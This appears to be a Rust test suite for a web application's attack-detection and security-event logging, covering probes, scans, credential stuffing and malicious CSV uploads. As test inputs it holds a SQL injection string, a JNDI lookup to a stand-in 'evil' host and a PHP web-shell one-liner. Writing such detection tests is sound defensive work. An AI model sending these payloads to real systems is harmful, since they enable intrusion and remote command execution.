use app::models::{SecurityEvent, SecurityEventKind, User};
use laravel::http::client::Attachment;
use laravel::testing::prelude::*;

const SQLI_QUERY: &str = "1'%20union%20select%201--";

async fn attack_events() -> laravel::Result<Vec<SecurityEvent>> {
    Ok(SecurityEvent::query()
        .order_by(SecurityEvent::id.asc())
        .get()
        .await?
        .into_iter()
        .filter(|event| event.event.starts_with("attack."))
        .collect())
}

async fn single_attack(kind: SecurityEventKind) -> laravel::Result<SecurityEvent> {
    let mut events = attack_events().await?;
    assert_eq!(events.len(), 1, "expected one attack event, got {events:?}");
    let event = events.remove(0);
    assert_eq!(event.event, kind.as_str());

    Ok(event)
}

#[laravel::test]
async fn probes_of_unknown_paths_are_recorded_with_request_context(app: Application) -> laravel::Result<()> {
    let response = app.get("/.env").with_ip([203, 0, 113, 9]).await;
    response.assert_not_found();

    let event = single_attack(SecurityEventKind::AttackProbe).await?;
    assert_eq!(event.subject.as_deref(), Some("/.env"));
    assert_eq!(event.ip.as_deref(), Some("203.0.113.9"));
    assert_eq!(event.metadata["rule"], json!("attack.probe"));
    assert_eq!(event.metadata["matches"], json!(["attack.probe"]));
    assert_eq!(event.metadata["location"], json!("path"));
    assert_eq!(event.metadata["excerpt"], json!("/.env"));

    let context = event.context.expect("request context stored");
    assert_eq!(context.get("route"), None);
    assert_eq!(context["method"], json!("GET"));
    assert_eq!(context["request_id"].as_str(), response.header("x-request-id"));

    Ok(())
}

#[laravel::test]
async fn injection_in_the_query_string_is_recorded_without_changing_the_response(
    app: Application,
) -> laravel::Result<()> {
    app.get(format!("/login?redirect={SQLI_QUERY}")).await.assert_ok();

    let event = single_attack(SecurityEventKind::AttackSqli).await?;
    assert_eq!(event.subject.as_deref(), Some("/login"));
    assert_eq!(event.metadata["location"], json!("query"));

    Ok(())
}

#[laravel::test]
async fn only_the_offending_parameter_is_stored(app: Application) -> laravel::Result<()> {
    app.get(format!("/?token=SECRET123&q={SQLI_QUERY}")).await.assert_ok();

    let event = single_attack(SecurityEventKind::AttackSqli).await?;
    let row = json!(event).to_string();
    assert!(!row.contains("SECRET123"), "{row}");

    Ok(())
}

#[laravel::test]
async fn token_like_path_segments_are_redacted(app: Application) -> laravel::Result<()> {
    let token = "a1B2-c3D4_".repeat(7)[..64].to_owned();

    app.get(format!("/reset-password/{token}?q={SQLI_QUERY}")).await;
    let event = single_attack(SecurityEventKind::AttackSqli).await?;
    assert_eq!(event.subject.as_deref(), Some("/reset-password/{redacted}"));
    let row = json!(event).to_string();
    assert!(!row.contains(&token), "{row}");

    app.get(format!("/reset-password/{token}/.env.php")).await;
    let probe = SecurityEvent::first_where(SecurityEvent::event.eq(SecurityEventKind::AttackProbe.as_str()))
        .await?
        .expect("attack.probe event recorded");
    assert_eq!(probe.metadata["excerpt"], json!("/reset-password/{redacted}/.env.php"));
    let row = json!(probe).to_string();
    assert!(!row.contains(&token), "{row}");

    Ok(())
}

#[laravel::test]
async fn injection_in_the_user_agent_is_recorded(app: Application) -> laravel::Result<()> {
    app.get("/login")
        .header("user-agent", "${jndi:ldap://evil/a}")
        .await
        .assert_ok();

    let event = single_attack(SecurityEventKind::AttackTemplateInjection).await?;
    assert_eq!(event.metadata["location"], json!("user_agent"));

    Ok(())
}

#[laravel::test]
async fn scanner_user_agents_are_recorded(app: Application) -> laravel::Result<()> {
    app.get("/login").header("user-agent", "sqlmap/1.7").await.assert_ok();

    single_attack(SecurityEventKind::AttackScanner).await?;

    Ok(())
}

fn app_with_low_scan_thresholds() -> Application {
    app::testing::configure()
        .with_envs([
            ("SECURITY_SPIKE_THRESHOLD", "3"),
            ("SECURITY_SCAN_THRESHOLD", "5"),
            ("SECURITY_SCAN_WINDOW_MINUTES", "5"),
        ])
        .create()
}

#[laravel::test(app = app_with_low_scan_thresholds)]
async fn a_burst_of_missing_paths_is_one_scan_and_capped_probes_per_network(app: Application) -> laravel::Result<()> {
    let count = |kind: SecurityEventKind| {
        SecurityEvent::query()
            .filter(SecurityEvent::event.eq(kind.as_str()))
            .count()
    };

    for (ip, bursts) in [([203, 0, 113, 9], 1), ([198, 51, 100, 7], 2)] {
        for i in 0..5 {
            for path in [
                format!("/.env-{i}"),
                format!("/wp-admin/{i}"),
                format!("/old/{i}.php"),
                format!("/missing/{i}"),
            ] {
                app.get(path).with_ip(ip).await.assert_not_found();
            }
        }

        assert_eq!(count(SecurityEventKind::AttackProbe).await?, 3 * bursts);
        assert_eq!(count(SecurityEventKind::AttackScan).await?, bursts);
    }

    let scan = SecurityEvent::first_where(SecurityEvent::event.eq(SecurityEventKind::AttackScan.as_str()))
        .await?
        .expect("attack.scan event recorded");
    assert_eq!(scan.subject.as_deref(), Some("203.0.113.9"));
    assert_eq!(scan.metadata, json!({ "not_found_count": 6, "window_minutes": 5 }));
    assert_eq!(
        scan.context.expect("request context stored")["route"],
        json!("/{fallback}")
    );

    Ok(())
}

#[laravel::test(app = app_with_low_scan_thresholds)]
async fn scans_are_counted_in_a_fixed_window(app: Application) -> laravel::Result<()> {
    let scans = || {
        SecurityEvent::query()
            .filter(SecurityEvent::event.eq(SecurityEventKind::AttackScan.as_str()))
            .count()
    };
    let miss = async |times: usize| {
        for _ in 0..times {
            app.get("/missing").await.assert_not_found();
        }
    };

    miss(3).await;
    app.travel(4.minutes());
    miss(2).await;
    assert_eq!(scans().await?, 0);
    miss(1).await;
    assert_eq!(scans().await?, 1);
    miss(10).await;
    assert_eq!(scans().await?, 1);

    app.travel(2.minutes());
    miss(5).await;
    assert_eq!(scans().await?, 1);
    miss(1).await;
    assert_eq!(scans().await?, 2);

    Ok(())
}

fn app_with_scan_detection_off() -> Application {
    app::testing::configure()
        .with_env("SECURITY_SCAN_THRESHOLD", "0")
        .create()
}

#[laravel::test(app = app_with_scan_detection_off)]
async fn a_zero_scan_threshold_turns_scan_detection_off(app: Application) -> laravel::Result<()> {
    for i in 0..30 {
        app.get(format!("/missing/{i}")).await.assert_not_found();
    }

    assert!(attack_events().await?.is_empty());

    Ok(())
}

#[laravel::test]
async fn filtering_the_security_table_records_no_attack_events(app: Application) -> laravel::Result<()> {
    let admin = User::factory().admin().create().await?;

    app.get(format!(
        "/security?search=&sort=created_at&direction=desc&page=2&per_page=25&severity=high\
         &event=attack.sqli&user={}&from=2026-01-01&to=2026-12-31",
        admin.id
    ))
    .acting_as(&admin)
    .await
    .assert_ok();

    let events = attack_events().await?;
    assert!(events.is_empty(), "{events:?}");

    Ok(())
}

#[laravel::test]
async fn ordinary_traffic_records_no_attack_events(app: Application) -> laravel::Result<()> {
    let user = User::factory().create().await?;
    let admin = User::factory().admin().create().await?;

    app.get("/").await.assert_ok();
    app.get("/login").await.assert_ok();
    app.get("/up").await.assert_ok();
    let stale = app.get("/dashboard").header("x-inertia", "true").acting_as(&user).await;
    app.get("/dashboard")
        .header("x-inertia", "true")
        .header(
            "x-inertia-version",
            stale.header("x-inertia-version").unwrap_or_default(),
        )
        .acting_as(&user)
        .await
        .assert_ok();
    app.get("/security?search=union").acting_as(&admin).await.assert_ok();
    app.get("/security?search=o'brien").acting_as(&admin).await.assert_ok();
    app.get("/login")
        .header(
            "user-agent",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        )
        .await
        .assert_ok();

    let events = attack_events().await?;
    assert!(events.is_empty(), "{events:?}");

    Ok(())
}

fn app_with_low_stuffing_threshold() -> Application {
    app::testing::configure()
        .with_env("SECURITY_STUFFING_THRESHOLD", "3")
        .create()
}

async fn fail_login(app: &Application, email: &str) {
    app.post("/login")
        .with_ip([203, 0, 113, 9])
        .form([("email", email), ("password", "wrong-password")])
        .await
        .assert_redirect();
}

#[laravel::test(app = app_with_low_stuffing_threshold)]
async fn failed_logins_for_many_emails_are_one_credential_stuffing_attack(app: Application) -> laravel::Result<()> {
    for i in 0..5 {
        fail_login(&app, &format!("victim{i}@example.com")).await;
    }

    let event = single_attack(SecurityEventKind::AttackCredentialStuffing).await?;
    assert_eq!(event.subject.as_deref(), Some("203.0.113.9"));
    assert_eq!(event.metadata, json!({ "distinct_emails": 4, "window_minutes": 10 }));

    Ok(())
}

#[laravel::test(app = app_with_low_stuffing_threshold)]
async fn repeated_failures_for_one_email_are_not_credential_stuffing(app: Application) -> laravel::Result<()> {
    for i in 0..10 {
        let email = if i % 2 == 0 {
            "victim@example.com"
        } else {
            "Victim@Example.com"
        };
        fail_login(&app, email).await;
    }

    assert!(attack_events().await?.is_empty());

    Ok(())
}

fn app_with_database_cache() -> Application {
    app::testing::configure()
        .with_envs([("SECURITY_STUFFING_THRESHOLD", "3"), ("CACHE_STORE", "database")])
        .create()
}

#[laravel::test(app = app_with_database_cache)]
async fn an_email_longer_than_a_cache_key_still_counts_toward_stuffing(app: Application) -> laravel::Result<()> {
    let domain = format!("{}.{}.{}.com", "b".repeat(60), "c".repeat(60), "d".repeat(59));
    let long = format!("{}@{domain}", "a".repeat(64));
    assert_eq!(long.len(), 250);

    for email in ["one@example.com", "two@example.com", "three@example.com", &long] {
        fail_login(&app, email).await;
    }

    single_attack(SecurityEventKind::AttackCredentialStuffing).await?;

    Ok(())
}

fn app_with_stuffing_detection_off() -> Application {
    app::testing::configure()
        .with_env("SECURITY_STUFFING_THRESHOLD", "0")
        .create()
}

#[laravel::test(app = app_with_stuffing_detection_off)]
async fn a_zero_stuffing_threshold_turns_stuffing_detection_off(app: Application) -> laravel::Result<()> {
    for i in 0..15 {
        fail_login(&app, &format!("victim{i}@example.com")).await;
    }

    assert!(attack_events().await?.is_empty());

    Ok(())
}

async fn assert_malicious_upload_is_rejected(app: &Application, table: &str, csv: &str) -> laravel::Result<()> {
    let admin = User::factory().admin().create().await?;
    let filename = format!("{table}.csv");

    app.post(format!("/{table}/import"))
        .acting_as(&admin)
        .attach("file", Attachment::from_data(csv.as_bytes().to_vec(), &filename))
        .await
        .assert_invalid(&["file"]);

    let event = single_attack(SecurityEventKind::AttackMaliciousUpload).await?;
    assert_eq!(event.user_id, Some(admin.id));
    assert_eq!(event.subject.as_deref(), Some(table));
    assert_eq!(
        event.metadata,
        json!({ "table": table, "filename": filename, "size": csv.len(), "signature": "php_tag" })
    );

    Ok(())
}

#[laravel::test]
async fn a_users_csv_carrying_a_script_is_rejected_and_recorded(app: Application) -> laravel::Result<()> {
    let csv = "<?php system($_GET['c']); ?>\nname,email\nShell,shell@example.com\n";

    assert_malicious_upload_is_rejected(&app, "users", csv).await?;
    app.assert_database_missing("users", json!({ "email": "shell@example.com" }))
        .await;

    Ok(())
}

#[laravel::test]
async fn a_posts_csv_carrying_a_script_is_rejected_and_recorded(app: Application) -> laravel::Result<()> {
    let csv = "<?php system($_GET['c']); ?>\ntitle,body\nShell,A plain body\n";

    assert_malicious_upload_is_rejected(&app, "posts", csv).await?;
    app.assert_database_missing("posts", json!({ "title": "Shell" })).await;

    Ok(())
}

#[laravel::test]
async fn a_clean_csv_imports_without_an_attack_event(app: Application) -> laravel::Result<()> {
    let admin = User::factory().admin().create().await?;

    app.post("/posts/import")
        .acting_as(&admin)
        .attach(
            "file",
            Attachment::from_data(b"title,body\nHello,A plain body\n".to_vec(), "posts.csv"),
        )
        .await
        .assert_redirect();

    app.assert_database_has("posts", json!({ "title": "Hello" })).await;
    assert!(attack_events().await?.is_empty());

    Ok(())
}

#[laravel::test]
async fn post_bodies_that_quote_code_import_normally(app: Application) -> laravel::Result<()> {
    let admin = User::factory().admin().create().await?;
    let csv = "title,body\nBatch,\"system(\"\"pause\"\")\"\nJs,\"eval(\"\"x\"\")\"\nPhp,<?php echo 1; ?>\n";

    app.post("/posts/import")
        .acting_as(&admin)
        .attach("file", Attachment::from_data(csv.as_bytes().to_vec(), "posts.csv"))
        .await
        .assert_redirect();

    for title in ["Batch", "Js", "Php"] {
        app.assert_database_has("posts", json!({ "title": title })).await;
    }
    assert!(attack_events().await?.is_empty());

    Ok(())
}

#[laravel::test]
async fn a_post_body_with_script_markup_imports_normally(app: Application) -> laravel::Result<()> {
    let admin = User::factory().admin().create().await?;

    app.post("/posts/import")
        .acting_as(&admin)
        .attach(
            "file",
            Attachment::from_data(
                b"title,body\nTutorial,<script>alert(1)</script>\n".to_vec(),
                "posts.csv",
            ),
        )
        .await
        .assert_redirect();

    app.assert_database_has(
        "posts",
        json!({ "title": "Tutorial", "body": "<script>alert(1)</script>" }),
    )
    .await;
    assert!(attack_events().await?.is_empty());

    Ok(())
}
